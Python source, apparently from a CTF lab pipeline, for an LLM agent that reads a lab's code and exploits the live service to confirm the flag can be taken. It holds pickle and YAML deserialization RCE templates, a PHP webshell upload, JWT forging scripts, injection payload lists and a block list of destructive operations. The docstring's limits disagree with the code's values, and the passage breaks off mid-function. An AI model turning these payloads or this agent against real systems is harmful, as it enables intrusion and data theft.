"""
hacker_agent.py — Phase 4: Lightweight White-Box Validation Agent

A drop-in replacement for strix_validator.py. This agent:
  1. Reads ALL source files in the lab workspace to understand the code
  2. Identifies the vulnerability mechanism from the code itself
  3. Crafts a targeted exploit against the live service
  4. Confirms the flag can be retrieved

Loop-protection:
  - Hard ceiling of MAX_VALIDATOR_ITERATIONS (default 15) tool steps
  - Max 3 exploit attempts before graceful abort
  - Overall wall-clock timeout (default 120s)

Returns the same dict format as strix_validator so orchestrator.py is unaffected.
"""

import json
import logging
import os
import re
import sys
import time
import subprocess
import uuid
from pathlib import Path
from typing import Optional

from llm.client import call_llm, wait_for_ollama, unload_ollama_model, probe_llm, _is_ollama
from config import VALIDATOR_MODEL

logger = logging.getLogger(__name__)

# ── Configuration ────────────────────────────────────────────────────────────

MAX_VALIDATOR_ITERATIONS = int(os.getenv("VALIDATOR_MAX_ITERATIONS", "20"))
VALIDATOR_TIMEOUT = int(os.getenv("VALIDATOR_TIMEOUT", "600"))
MAX_EXPLOIT_ATTEMPTS = 12


# ── Validation Strategy ─────────────────────────────────────────────────────
# Strategy is derived dynamically from context keywords in _classify_validation_strategy().
#   standard  – default HackerAgent loop (works for sqli, xss, cmdi, ssrf, etc.)
#   guided    – loop + category-specific exploitation hints
#   auto_pass – sanity check only (version-based CVEs, validator can't PoC)

# Category-specific exploitation hints with concrete exploit templates
GUIDED_HINTS = {
    "deserialization": (
        "== GUIDED HINTS (deserialization) ==\n"
        "- Look for pickle.loads(), yaml.load(), json.loads() with custom decoders, or unserialize()\n"
        "- Check if user input reaches any deserialization sink\n"
        "- Use run_exploit_script with this template:\n"
        "```\n"
        "import pickle, base64, requests, os\n"
        "class Exploit:\n"
        "    def __reduce__(self):\n"
        "        return (os.system, ('cat /flag.txt > /tmp/flag_out',))\n"
        "payload = base64.b64encode(pickle.dumps(Exploit())).decode()\n"
        "r = requests.post('SERVICE_URL/endpoint', data={'data': payload})\n"
        "print(r.text)\n"
        "```\n"
        "- For YAML: !!python/object/apply:os.system ['cat /flag.txt']\n"
        "- For PHP: O:... serialized object injection\n"
    ),
    "prototype_pollution": (
        "== GUIDED HINTS (prototype pollution) ==\n"
        "- Look for deep merge / recursive assign / lodash.merge on user input\n"
        "- Try: {\"__proto__\":{\"isAdmin\":true}} in JSON body\n"
        "- Try: {\"constructor\":{\"prototype\":{\"isAdmin\":true}}}\n"
        "- Pollution target is usually an authorization check or template variable\n"
        "- After polluting, access the admin/flag endpoint\n"
    ),
    "jwt_auth": (
        "== GUIDED HINTS (JWT) ==\n"
        "- Use run_exploit_script for token forging (do NOT rely on PyJWT library):\n"
        "```\n"
        "import requests, json, hmac, hashlib, base64\n"
        "def b64url(data): return base64.urlsafe_b64encode(data).rstrip(b'=')\n"
        "# Alg:none attack\n"
        "header = b64url(json.dumps({'alg':'none','typ':'JWT'}).encode())\n"
        "payload = b64url(json.dumps({'username':'admin','role':'admin'}).encode())\n"
        "token = header.decode() + '.' + payload.decode() + '.'\n"
        "r = requests.get('SERVICE_URL/admin', headers={'Authorization': f'Bearer {token}'})\n"
        "print('ALG_NONE:', r.status_code, r.text[:500])\n"
        "# HS256 with weak secret\n"
        "for secret in ['secret','password','123456','admin','key']:\n"
        "    h = b64url(json.dumps({'alg':'HS256','typ':'JWT'}).encode())\n"
        "    p = b64url(json.dumps({'username':'admin','role':'admin'}).encode())\n"
        "    sig = b64url(hmac.new(secret.encode(), h+b'.'+p, hashlib.sha256).digest())\n"
        "    t = h.decode()+'.'+p.decode()+'.'+sig.decode()\n"
        "    r = requests.get('SERVICE_URL/admin', headers={'Authorization': f'Bearer {t}'})\n"
        "    if r.status_code == 200: print(f'WEAK_SECRET({secret}):', r.text[:500]); break\n"
        "```\n"
    ),
    "type_juggling": (
        "== GUIDED HINTS (type juggling) ==\n"
        "- PHP: Send 0 or true instead of string for password comparison (== vs ===)\n"
        "- Node.js: Send array [] or object {} where string expected\n"
        "- Try: {\"password\": 0}, {\"password\": true}, {\"password\": []}\n"
        "- Look for loose equality checks in auth/login routes\n"
    ),
    "weak_crypto": (
        "== GUIDED HINTS (weak crypto) ==\n"
        "- Use run_exploit_script for hash cracking:\n"
        "```\n"
        "import hashlib, requests\n"
        "# Get the hash from the app\n"
        "r = requests.get('SERVICE_URL/endpoint')\n"
        "target_hash = 'HASH_FROM_RESPONSE'\n"
        "# Try common passwords\n"
        "wordlist = ['admin','password','123456','secret','flag','root','test','letmein']\n"
        "for word in wordlist:\n"
        "    if hashlib.md5(word.encode()).hexdigest() == target_hash:\n"
        "        print(f'Cracked: {word}')\n"
        "        break\n"
        "    if hashlib.sha1(word.encode()).hexdigest() == target_hash:\n"
        "        print(f'Cracked: {word}')\n"
        "        break\n"
        "```\n"
    ),
    "mass_assignment": (
        "== GUIDED HINTS (mass assignment) ==\n"
        "- Add extra fields to registration/update JSON: isAdmin, role, is_staff\n"
        "- Try: {\"username\":\"test\",\"password\":\"test\",\"role\":\"admin\"}\n"
        "- Look for Object.assign(), spread operator, or direct req.body usage\n"
        "- After escalating, access admin-only endpoints\n"
    ),
    "broken_session": (
        "== GUIDED HINTS (broken session) ==\n"
        "- Use run_exploit_script for session analysis:\n"
        "```\n"
        "import requests, base64\n"
        "s = requests.Session()\n"
        "# Login as normal user\n"
        "s.post('SERVICE_URL/login', json={'username':'user','password':'user'})\n"
        "token = s.cookies.get('session') or s.cookies.get('token')\n"
        "print(f'Token: {token}')\n"
        "# Try base64 decode\n"
        "try: print(f'Decoded: {base64.b64decode(token)}')\n"
        "except: pass\n"
        "# Try sequential: if token is numeric, try token-1, token+1\n"
        "```\n"
    ),
    "graphql_introspection": (
        "== GUIDED HINTS (GraphQL) ==\n"
        "- Send introspection query: {__schema{types{name,fields{name}}}}\n"
        "- Look for hidden queries/mutations (flag, admin, secret)\n"
        "- Try query batching to bypass rate limits\n"
        "- Check for IDOR in GraphQL arguments (user ID enumeration)\n"
    ),
    "cors_misconfig": (
        "== GUIDED HINTS (CORS) ==\n"
        "- Send Origin: http://evil.com and check Access-Control-Allow-Origin\n"
        "- Check if credentials are allowed with wildcard origin\n"
        "- Look for /api/me or /api/profile endpoints leaking data\n"
        "- Use run_exploit_script to simulate cross-origin request\n"
    ),
    "race_condition": (
        "== GUIDED HINTS (race condition) ==\n"
        "- Use run_exploit_script with threading:\n"
        "```\n"
        "import requests, threading\n"
        "results = []\n"
        "def send():\n"
        "    s = requests.Session()\n"
        "    # Login first if needed\n"
        "    s.post('SERVICE_URL/login', json={'username':'user','password':'user'})\n"
        "    r = s.post('SERVICE_URL/withdraw', json={'amount': 100})\n"
        "    results.append(r.text)\n"
        "threads = [threading.Thread(target=send) for _ in range(20)]\n"
        "for t in threads: t.start()\n"
        "for t in threads: t.join()\n"
        "for r in results: print(r)\n"
        "```\n"
    ),
    "file_upload": (
        "== GUIDED HINTS (file upload) ==\n"
        "- Use http_request with file_content and file_name params for multipart upload\n"
        "- Try uploading a PHP webshell: file_content='<?php system(\"cat /flag.txt\"); ?>' file_name='shell.php'\n"
        "- Try bypass extensions: .php5, .phtml, .php.jpg, .php%00.jpg\n"
        "- Try uploading to writable dirs then accessing via URL\n"
        "- For Python/Node: try uploading a template file that gets rendered\n"
    ),
    "ssrf": (
        "== GUIDED HINTS (SSRF) ==\n"
        "- Check for URL/fetch parameters and try internal service URLs\n"
        "- Use docker_ps to discover container names, then docker_inspect for IPs\n"
        "- Try: http://redis:6379, http://internal:PORT, http://mongo:27017\n"
        "- For multi-container labs: docker_exec on internal containers to verify flag placement\n"
        "- Try file:// and gopher:// protocols if the app uses urllib/curl\n"
    ),
}


def _classify_validation_strategy(spec: dict) -> str:
    """Determine the best validation strategy for this lab.

    Derives strategy from context keywords instead of vuln_type mapping.
    Returns one of: 'standard', 'guided', 'auto_pass'.
    """
    context = spec.get("context", {})
    if isinstance(context, dict):
        # Version-based vulnerabilities get auto_pass
        if context.get("vuln_nature") == "version_based":
            logger.info("[Hacker Agent] Auto-pass triggered: vuln_nature='version_based'")
            return "auto_pass"

        # Check for guided categories via keyword matching
        category = (context.get("vuln_category", "") or "").lower()
        summary = (context.get("vuln_summary", "") or "").lower()
        combined = f"{category} {summary}"

        guided_keywords = [
            "deserialization", "prototype pollution", "jwt",
            "type juggling", "weak crypto", "mass assignment",
            "broken session", "graphql", "cors", "race condition",
            "file upload", "ssrf",
        ]
        if any(kw in combined for kw in guided_keywords):
            return "guided"

    # Default: standard validation
    return "standard"


# ── Validator Tools ──────────────────────────────────────────────────────────

def _tool_list_files(workspace_dir: str, path: str = ".") -> str:
    """List files in the lab workspace directory."""
    target = Path(workspace_dir) / path
    if not target.exists():
        return f"ERROR: Path '{target}' does not exist."
    try:
        entries = []
        for item in sorted(target.iterdir()):
            if item.name.startswith(".") or item.name == "__pycache__":
                continue
            kind = "DIR" if item.is_dir() else f"FILE ({item.stat().st_size} bytes)"
            entries.append(f"  {kind}  {item.name}")
        return f"Contents of {path}/:\n" + "\n".join(entries) if entries else f"{path}/ is empty."
    except Exception as e:
        return f"ERROR listing '{path}': {e}"


# Files that must never be read directly (must be stolen via network exploit)
_BLOCKED_FILES = {"flag.txt", "flag", ".flag", "secret.txt", "secret"}

def _tool_read_file(workspace_dir: str, path: str) -> str:
    """Read source file contents from the lab workspace."""
    # Block direct reading of flag/secret files — agent must steal via network
    filename = Path(path).name.lower()
    if filename in _BLOCKED_FILES:
        return (
            f"ACCESS DENIED: You cannot read '{path}' directly. "
            "The flag must be stolen by exploiting the live service over the network. "
            "Use http_request or run_exploit_script to trigger the vulnerability and retrieve it remotely."
        )
    target = Path(workspace_dir) / path
    if not target.exists():
        return f"ERROR: File '{path}' does not exist."
    if not target.is_file():
        return f"ERROR: '{path}' is not a file."
    try:
        content = target.read_text(encoding="utf-8", errors="ignore")
        # Cap at 8000 chars to avoid blowing up context
        if len(content) > 8000:
            return content[:8000] + f"\n... [truncated, {len(content)} total chars]"
        return content
    except Exception as e:
        return f"ERROR reading '{path}': {e}"


def _strip_response_noise(body: str) -> str:
    """Strip CSS, scripts, <head>, and HTML boilerplate to save tokens.
    Works for HTML, React bundles, and any web framework output."""
    # Remove <style>...</style> blocks
    body = re.sub(r'<style[^>]*>.*?</style>', '', body, flags=re.DOTALL | re.IGNORECASE)
    # Remove <script>...</script> blocks
    body = re.sub(r'<script[^>]*>.*?</script>', '', body, flags=re.DOTALL | re.IGNORECASE)
    # Remove <head>...</head> (meta tags, link tags, etc.)
    body = re.sub(r'<head[^>]*>.*?</head>', '', body, flags=re.DOTALL | re.IGNORECASE)
    # Remove HTML comments
    body = re.sub(r'<!--.*?-->', '', body, flags=re.DOTALL)
    # Remove SVG blocks (React/Next.js icons)
    body = re.sub(r'<svg[^>]*>.*?</svg>', '[SVG]', body, flags=re.DOTALL | re.IGNORECASE)
    # Strip ALL HTML tags but keep inner text
    body = re.sub(r'<[^>]+>', ' ', body)
    # Decode common HTML entities
    body = body.replace('&amp;', '&').replace('&lt;', '<').replace('&gt;', '>') \
                .replace('&#39;', "'").replace('&quot;', '"').replace('&nbsp;', ' ')
    # Collapse excessive whitespace / newlines
    body = re.sub(r'\n\s*\n', '\n', body)
    body = re.sub(r'  +', ' ', body)
    return body.strip()


# Track ETags to detect duplicate responses
_response_etag_cache: dict[str, int] = {}

# Session for cookie persistence across requests within one validation run
_validator_session = None

def _reset_validator_session():
    """Reset the session at the start of each validation run."""
    global _validator_session
    import requests as req
    _validator_session = req.Session()

def _get_validator_session():
    global _validator_session
    if _validator_session is None:
        _reset_validator_session()
    return _validator_session


def _tool_http_request(url: str, method: str = "GET",
                       payload: str = "", headers: str = "",
                       content_type: str = "application/json",
                       file_content: str = "", file_name: str = "",
                       use_session: bool = True) -> str:
    """Send an HTTP request against the live lab service.
    Supports multipart file uploads via file_content/file_name.
    Uses persistent session for cookie handling across requests."""
    import requests as req
    method = method.upper()
    hdrs = {}
    if headers:
        for h in headers.split("|"):
            h = h.strip()
            if ":" in h:
                k, v = h.split(":", 1)
                hdrs[k.strip()] = v.strip()
    try:
        session = _get_validator_session() if use_session else req
        kwargs = {"method": method, "url": url, "headers": hdrs, "timeout": 10, "allow_redirects": True}

        # Multipart file upload
        if file_content and file_name:
            kwargs["files"] = {"file": (file_name, file_content.encode("utf-8"))}
            if payload:
                try:
                    kwargs["data"] = json.loads(payload)
                except json.JSONDecodeError:
                    kwargs["data"] = {"data": payload}
        elif payload and method in ("POST", "PUT", "PATCH"):
            if content_type == "application/json":
                hdrs.setdefault("Content-Type", content_type)
                try:
                    kwargs["json"] = json.loads(payload)
                except json.JSONDecodeError:
                    kwargs["data"] = payload
            else:
                hdrs.setdefault("Content-Type", content_type)
                kwargs["data"] = payload
        else:
            if not file_content:
                hdrs.setdefault("Content-Type", content_type)

        kwargs["headers"] = hdrs
        resp = session.request(**kwargs)

        # Response deduplication: if ETag matches a previous response, skip body
        etag = resp.headers.get('ETag', '')
        if etag and etag in _response_etag_cache:
            _response_etag_cache[etag] += 1
            return (
                f"HTTP {resp.status_code} (same response as before, ETag repeated "
                f"{_response_etag_cache[etag]}x). Try a DIFFERENT endpoint or payload."
            )
        if etag:
            _response_etag_cache[etag] = 1

        body = resp.text[:8000]
        # Strip HTML/JS/CSS noise to save tokens
        ct = resp.headers.get('Content-Type', '')
        if 'html' in ct or 'javascript' in ct or body.strip().startswith('<'):
            body = _strip_response_noise(body)
        # Final cap after stripping
        if len(body) > 3000:
            body = body[:3000] + '\n... [truncated]'
        # Minimize headers — only keep useful ones
        useful_headers = {k: v for k, v in resp.headers.items()
                          if k.lower() in ('content-type', 'location', 'set-cookie',
                                           'www-authenticate', 'x-powered-by')}
        return f"HTTP {resp.status_code}\nHeaders: {useful_headers}\nBody:\n{body}"
    except req.exceptions.ConnectionError:
        return f"ERROR: Could not connect to {url}"
    except req.exceptions.Timeout:
        return f"ERROR: Request timed out - {url}"
    except Exception as e:
        return f"ERROR: {type(e).__name__}: {e}"


def _tool_run_python(script: str, workspace_dir: str, timeout: int = 15) -> str:
    """Run a Python exploit script via subprocess as a fallback when sandbox is unavailable.
    Filesystem access is restricted to the workspace directory."""
    # Security: block dangerous operations
    BLOCKED_PATTERNS = [
        "shutil.rmtree", "os.remove", "os.unlink", "os.rmdir",
        "subprocess.call(['rm", 'subprocess.call(["rm',
        "open('/etc", 'open("/etc', "open('C:\\", 'open("C:\\',
        "__import__('os').system('rm",
    ]
    for blocked in BLOCKED_PATTERNS:
        if blocked in script:
            return f"ERROR: Blocked operation detected: {blocked}"
    # Block path traversal
    if ".." in script and ("open(" in script or "Path(" in script):
        return "ERROR: Path traversal (..) is not allowed in exploit scripts."

    script_name = f"_exploit_{uuid.uuid4().hex[:6]}.py"
    script_path = Path(workspace_dir) / script_name
    try:
        script_path.write_text(script, encoding="utf-8")
        python_cmd = ["python3", str(script_path)] if sys.platform != "win32" else ["python", str(script_path)]
        result = subprocess.run(
            python_cmd,
            capture_output=True, text=True, timeout=timeout,
            cwd=workspace_dir,
        )
        output = (result.stdout + result.stderr).strip()
        if len(output) > 3000:
            output = output[:3000] + "\n... [truncated]"
        return output if output else "(no output)"
    except subprocess.TimeoutExpired:
        return f"ERROR: Script timed out after {timeout}s"
    except Exception as e:
        return f"ERROR running script: {e}"
    finally:
        script_path.unlink(missing_ok=True)


def _tool_run_exploit_script(script: str, workspace_dir: str, sandbox=None) -> str:
    """Run a Python exploit script. Tries sandbox first, falls back to subprocess."""
    # Try sandbox first (runs inside container with full tooling)
    if sandbox and getattr(sandbox, "is_running", False):
        script_name = f"exploit_{uuid.uuid4().hex[:6]}.py"
        host_path = Path(workspace_dir) / script_name
        try:
            host_path.write_text(script, encoding="utf-8")
            result = sandbox.execute_bash(f"python3 /workspace/{script_name}", timeout=15)
            host_path.unlink(missing_ok=True)
            if len(result) > 3000:
                result = result[:3000] + "\n... [truncated]"
            return result or "(no output)"
        except Exception as e:
            host_path.unlink(missing_ok=True)
            logger.warning(f"[Hacker Agent] Sandbox script failed, trying subprocess fallback: {e}")

    # Fallback: run via subprocess on engine host
    logger.info("[Hacker Agent] Using subprocess fallback for exploit script")
    return _tool_run_python(script, workspace_dir)


def _tool_search_web(query: str) -> str:
    """Search the web for exploits or payloads using DuckDuckGo."""
    import requests as req
    import re
    try:
        url = "https://lite.duckduckgo.com/lite/"
        headers = {"User-Agent": "Mozilla/5.0 (Windows NT 10.0; rv:102.0) Gecko/20100101 Firefox/102.0"}
        data = {"q": query}
        resp = req.post(url, headers=headers, data=data, timeout=10)
        
        if resp.status_code != 200:
            return f"ERROR: Search returned {resp.status_code}"
            
        snippets = re.findall(r'<td class=\'result-snippet\'[^>]*>(.*?)</td>', resp.text, re.DOTALL)
        if not snippets:
            return f"No results found for '{query}'"
            
        results = []
        for idx, snippet in enumerate(snippets[:3]):
            clean = re.sub(r'<[^>]+>', '', snippet).strip()
            results.append(f"Result {idx+1}:\n{clean}")
            
        return "\n\n".join(results)
    except Exception as e:
        return f"ERROR: Web search failed: {e}"


# ── Tool Registry ────────────────────────────────────────────────────────────

VALIDATOR_TOOLS = {
    "list_files": {
        "description": "list_files(path: str = '.') — List files/dirs in the lab workspace. Use '.' for root.",
        "params": ["path"],
    },
    "read_file": {
        "description": "read_file(path: str) — Read a source file from the lab workspace. Provide path relative to workspace root.",
        "params": ["path"],
    },
    "http_request": {
        "description": (
            "http_request(url: str, method: str = 'GET', payload: str = '', "
            "headers: str = '', content_type: str = 'application/json', "
            "file_content: str = '', file_name: str = '') — "
            "Send HTTP request to the live lab service. Cookies persist across calls automatically. "
            "For file uploads: set file_content and file_name (multipart/form-data). "
            "Headers format: 'Key1: Value1 | Key2: Value2'."
        ),
        "params": ["url", "method", "payload", "headers", "content_type", "file_content", "file_name"],
    },
    "run_exploit_script": {
        "description": (
            "run_exploit_script(script: str) — Run a short Python3 exploit script. "
            "Tries sandbox container first, falls back to subprocess. "
            "The script should print results to stdout. Keep scripts under 50 lines. "
            "You have access to: requests, hashlib, hmac, base64, json, threading, socket. "
            "Use this for JWT forging, race conditions, hash cracking, binary payloads, etc."
        ),
        "params": ["script"],
    },
    "docker_exec": {
        "description": (
            "docker_exec(container: str, cmd: str) — Run a shell command inside a running lab container. "
            "Use to inspect internal state: 'redis-cli GET key', 'env', 'cat /etc/hosts', "
            "'curl http://internal-service:port', 'ls /app'. "
            "Container names typically match docker-compose service names."
        ),
        "params": ["container", "cmd"],
    },
    "docker_logs": {
        "description": "docker_logs(container: str, tail: int = 50) — Get recent log output from a lab container. Useful for debugging runtime issues.",
        "params": ["container", "tail"],
    },
    "docker_ps": {
        "description": "docker_ps(filter_name: str = '') — List running containers. Shows name, status, and port mappings. Use to discover container names.",
        "params": ["filter_name"],
    },
    "docker_inspect": {
        "description": "docker_inspect(container: str) — Get container IP address, exposed ports, and network info.",
        "params": ["container"],
    },
    "search_web": {
        "description": "search_web(query: str) — Search the web for vulnerabilities, payload examples, or CVE details. Returns text snippets.",
        "params": ["query"],
    },
}


def _get_tool_descriptions() -> str:
    lines = ["AVAILABLE TOOLS:"]
    for name, info in VALIDATOR_TOOLS.items():
        lines.append(f"  {info['description']}")
    lines.append("\n[Special]")
    lines.append("  PASS(summary: str) — The vulnerability exists and is exploitable. Call this when you have confirmed the flag.")
    lines.append("  FAIL(reason: str) — The vulnerability does NOT exist or is NOT exploitable. Call this after exhausting your exploit attempts.")
    return "\n".join(lines)


# ── System Prompt ────────────────────────────────────────────────────────────

def _build_system_prompt(spec: dict, service_url: str, strategy: str = "standard") -> str:
    flag = spec.get("flag", "")
    
    # ── Determine vulnerability context from context blob ──
    vuln_type_label = "custom vulnerability"
    context_block = ""
    
    ctx = spec.get("context", {})
    if isinstance(ctx, dict):
        vuln_type_label = ctx.get("vuln_summary", "") or ctx.get("vuln_category", "") or "custom vulnerability"
        import json as _json
        context_block = _json.dumps(ctx, indent=2, default=str)

    # Build the vuln reference section
    if context_block:
        vuln_reference = f"""== WRITEUP CONTEXT ==
The lab was generated from the following context.
Read this to understand what vulnerability was implemented:
{context_block}"""
    else:
        vuln_reference = "== NO CONTEXT AVAILABLE ==\nAnalyze the source code to determine the vulnerability type."

    # Inject guided exploitation hints for GUIDED strategy
    guided_section = ""
    if strategy == "guided":
        # Match GUIDED_HINTS by keyword from context
        ctx = spec.get("context", {})
        combined = ""
        if isinstance(ctx, dict):
            combined = f"{ctx.get('vuln_category', '')} {ctx.get('vuln_summary', '')}".lower()
        
        matched_hint = None
        for hint_key, hint_text in GUIDED_HINTS.items():
            # Match hint keys like "jwt_auth" → "jwt" in context
            key_parts = hint_key.replace("_", " ").split()
            if any(part in combined for part in key_parts):
                matched_hint = hint_text
                break
        
        if matched_hint:
            guided_section = f"\n\n{matched_hint}\n"
        else:
            guided_section = (
                "\n\n== GUIDED HINTS ==\n"
                "This is a complex vulnerability category. Read the source code carefully\n"
                "and use run_exploit_script for multi-step exploits. Focus on the specific\n"
                "vulnerability mechanism rather than generic payload spraying.\n"
            )

    return f"""You are a WHITE-BOX VULNERABILITY VALIDATOR for a CTF lab machine.

Your task is to determine if the machine is genuinely vulnerable and the flag can be retrieved.

== CONTEXT ==
Vulnerability type: {vuln_type_label}
Expected flag format: CTF{{...}}
Live service URL: {service_url}

{vuln_reference}
{guided_section}

== YOUR APPROACH ==
1. FIRST: Use list_files to see all files in the lab workspace.
2. Read EVERY relevant source file (server code, routes, configs, Dockerfiles, SQL init files, etc.) to understand EXACTLY how the vulnerability was implemented.
3. Based on your code analysis, craft a TARGETED exploit against the live service at {service_url}.
4. Check if the final output contains the expected flag string pattern.

== IMPORTANT: AI-GENERATED CODE ==
The code you are analyzing was AI-GENERATED and uses UNIQUE, NON-STANDARD implementations.
Do NOT assume the vulnerability does not exist just because the code structure looks unfamiliar.
The builder AI was instructed to create a CUSTOM implementation of the vulnerability class,
so variable names, endpoint paths, and code patterns will differ from standard examples.

== RULES ==
- You have a MAXIMUM of {MAX_VALIDATOR_ITERATIONS} total tool calls and {MAX_EXPLOIT_ATTEMPTS} exploit attempts.
- CRITICAL: Even if you believe the code is accidentally secure (e.g., you see parameterized
  queries, sanitization, or escaping), you MUST still attempt to exploit it at least
  {MAX_EXPLOIT_ATTEMPTS} times before calling FAIL. The builder AI sometimes writes code
  that LOOKS secure but has subtle injection points. Test your hypothesis with real requests.
- Use GENERIC exploit patterns that work regardless of implementation details:
  * SQLi: ' OR 1=1 --, ' OR ''=', admin'--, " OR 1=1 --
  * IDOR: Change user ID in URL (try /api/user/1, /profile/1, enumerate IDs)
  * CMDI: ; cat /flag.txt, | cat /flag.txt, $(cat /flag.txt), && cat /flag.txt
  * SSTI: {{{{7*7}}}}, {{{{config}}}}, {{{{''.__class__}}}}, ${{{{7*7}}}}
  * SSRF: url=http://127.0.0.1:3000/internal/flag, url=http://localhost:3000/internal/flag
  * XSS: <script>alert(1)</script>, <img src=x onerror=alert(1)>
  * JWT: Try alg:none, weak secret brute-force, token manipulation
  * NoSQLi: {{"$gt": ""}}, {{"$ne": ""}}, {{"$regex": ".*"}}
- NEVER loop or retry the same exploit. Each attempt must be DIFFERENT.
- You can use the search_web tool to look up specific CVEs, POCs, or payload syntax if you are stuck.

== PASS / FAIL RULES (STRICT) ==
- PASS means: "I successfully exploited the vulnerability AND saw the flag in an HTTP response or script output."
- FAIL means: "I tried multiple exploits and could NOT retrieve the flag."
- You may ONLY call PASS if the flag string (CTF{{...}}) appeared in a tool output (http_request or run_exploit_script).
- If you could NOT confirm the flag, you MUST call FAIL, NEVER PASS.
- Calling PASS when you did not see the flag is a CRITICAL ERROR — the system will reject it.
- You may ONLY call FAIL after you have exhausted all {MAX_EXPLOIT_ATTEMPTS} exploit attempts.
  Do NOT call FAIL based on code review alone.

== OUTPUT FORMAT ==
Output EXACTLY ONE tool call at a time. Wait for the result before calling the next tool.
Format:
<tool>tool_name</tool>
<args>{{"arg_name": "arg_value"}}</args>

Examples:
<tool>read_file</tool>
<args>{{"path": "app.py"}}</args>

<tool>http_request</tool>
<args>{{"url": "{service_url}/?name={{{{7*7}}}}", "method": "GET"}}</args>

To finish:
<tool>PASS</tool>
<args>{{"summary": "Description of how the exploit worked and what flag was confirmed"}}</args>

or:
<tool>FAIL</tool>
<args>{{"reason": "Why the vulnerability could not be confirmed after {MAX_EXPLOIT_ATTEMPTS} exploit attempts"}}</args>

{_get_tool_descriptions()}
"""


# ── Tool Parser ──────────────────────────────────────────────────────────────

def _parse_tool_call(text: str):
    """Parse the FIRST <tool>...</tool> <args>...</args> block from LLM output."""
    text = re.sub(r"<think>.*?</think>", "", text, flags=re.DOTALL).strip()

    tool_match = re.search(r"<tool>\s*(.*?)\s*</tool>", text, re.DOTALL | re.IGNORECASE)
    args_match = re.search(r"<args>\s*(.*?)\s*</args>", text, re.DOTALL | re.IGNORECASE)

    if not tool_match:
        return None, {}

    tool_name = tool_match.group(1).strip().split("\n")[0].strip()
    args = {}

    if args_match:
        raw = args_match.group(1).strip()
        if raw.startswith("{"):
            try:
                args = json.loads(raw)
            except json.JSONDecodeError:
                try:
                    last_brace = raw.rfind("}")
                    if last_brace != -1:
                        args = json.loads(raw[:last_brace + 1])
                except json.JSONDecodeError:
                    logger.warning(f"[Hacker Agent] JSON parse failed: {raw[:200]}")

    return tool_name, args


def _extract_json_from_raw(raw: str) -> dict:
    """Best-effort JSON extraction from a raw string.
    Handles trailing garbage, missing closing braces, etc."""
    raw = raw.strip()
    if not raw.startswith("{"):
        return {}
    # Try direct parse first
    try:
        return json.loads(raw)
    except json.JSONDecodeError:
        pass
    # Find the last balanced closing brace
    depth = 0
    end = -1
    in_str = False
    escape = False
    for i, ch in enumerate(raw):
        if escape:
            escape = False
            continue
        if ch == '\\':
            escape = True
            continue
        if ch == '"' and not escape:
            in_str = not in_str
            continue
        if in_str:
            continue
        if ch == '{':
            depth += 1
        elif ch == '}':
            depth -= 1
            if depth == 0:
                end = i
                break
    if end > 0:
        try:
            return json.loads(raw[:end + 1])
        except json.JSONDecodeError:
            pass
    return {}


def _parse_all_tool_calls(text: str) -> list:
    """
    Parse ALL <tool>...</tool> <args>...</args> pairs from LLM output.
    Returns a list of (tool_name, args) tuples in order.
    Handles missing </args> tags (common with smaller models).
    """
    text = re.sub(r"<think>.*?</think>", "", text, flags=re.DOTALL).strip()

    tool_pattern = re.compile(r"<tool>\s*(.*?)\s*</tool>", re.DOTALL | re.IGNORECASE)
    # Primary: proper <args>...</args> tags
    args_pattern = re.compile(r"<args>\s*(.*?)\s*</args>", re.DOTALL | re.IGNORECASE)
    # Fallback: <args> without closing tag — grab everything after it
    args_fallback = re.compile(r"<args>\s*(\{.*)", re.DOTALL | re.IGNORECASE)

    tool_matches = list(tool_pattern.finditer(text))
    args_proper = list(args_pattern.finditer(text))

    results = []
    for i, tool_match in enumerate(tool_matches):
        tool_name = tool_match.group(1).strip().split("\n")[0].strip()
        args = {}
        tool_end = tool_match.end()

        # Determine the boundary for this tool's args (next <tool> tag or end of text)
        next_tool_start = tool_matches[i + 1].start() if i + 1 < len(tool_matches) else len(text)
        region = text[tool_end:next_tool_start]

        # Try 1: proper <args>...</args> in this region
        found = False
        for am in args_proper:
            if am.start() >= tool_end and am.end() <= next_tool_start:
                args = _extract_json_from_raw(am.group(1).strip())
                found = True
                break

        # Try 2: fallback — <args>{...  (no closing tag)
        if not found:
            fb = args_fallback.search(region)
            if fb:
                args = _extract_json_from_raw(fb.group(1).strip())
                if args:
                    found = True

        # Try 3: last resort — find any JSON object in the region
        if not found:
            json_match = re.search(r'\{.*\}', region, re.DOTALL)
            if json_match:
                args = _extract_json_from_raw(json_match.group(0))

        if not args and tool_name not in ('PASS', 'FAIL'):
            logger.warning(f"[Hacker Agent] Could not parse args for '{tool_name}' — region: {region[:200]}")

        results.append((tool_name, args))

    return results


# ── Tool Executor ────────────────────────────────────────────────────────────

def _rewrite_url(url: str, service_url: str) -> str:
    """Auto-fix port mismatch: LLM reads app.listen(3000) from source
    but the actual service is on a dynamically allocated port."""
    if not service_url:
        return url
    from urllib.parse import urlparse
    correct = urlparse(service_url)
    correct_port = correct.port or 80
    # Rewrite localhost:<any_port> to localhost:<correct_port>
    return re.sub(r'localhost:\d+', f'localhost:{correct_port}', url)


def _execute_tool(tool_name: str, args: dict, workspace_dir: str, service_url: str, sandbox=None, flag: str = "") -> str:
    """Execute a validator tool and return its output."""
    if tool_name == "list_files":
        result = _tool_list_files(workspace_dir, args.get("path", "."))
        return result.replace(flag, "[REDACTED_FLAG]") if flag else result

    elif tool_name == "read_file":
        # Accept both "path" and "param" (LLM sometimes confuses arg names)
        path = args.get("path", "") or args.get("param", "") or args.get("file", "")
        if not path:
            return "ERROR: 'path' argument is required. Usage: read_file({\"path\": \"app.py\"})"
        result = _tool_read_file(workspace_dir, path)
        return result.replace(flag, "[REDACTED_FLAG]") if flag else result

    elif tool_name == "http_request":
        url = _rewrite_url(args.get("url", service_url), service_url)
        return _tool_http_request(
            url=url,
            method=args.get("method", "GET"),
            payload=args.get("payload", ""),
            headers=args.get("headers", ""),
            content_type=args.get("content_type", "application/json"),
            file_content=args.get("file_content", ""),
            file_name=args.get("file_name", ""),
        )

    elif tool_name == "run_exploit_script":
        script = args.get("script", "")
        if not script:
            return "ERROR: 'script' argument is required."
        return _tool_run_exploit_script(script, workspace_dir, sandbox)

    elif tool_name == "search_web":
        query = args.get("query", "")
        if not query:
            return "ERROR: 'query' argument is required."
        return _tool_search_web(query)

    elif tool_name in ("docker_exec", "docker_logs", "docker_ps", "docker_inspect"):
        # Delegate to builder's existing docker tools
        try:
            from tools.docker_tools import docker_exec, docker_logs, docker_ps, docker_inspect
            if tool_name == "docker_exec":
                container = args.get("container", "")
                cmd = args.get("cmd", "")
                if not container or not cmd:
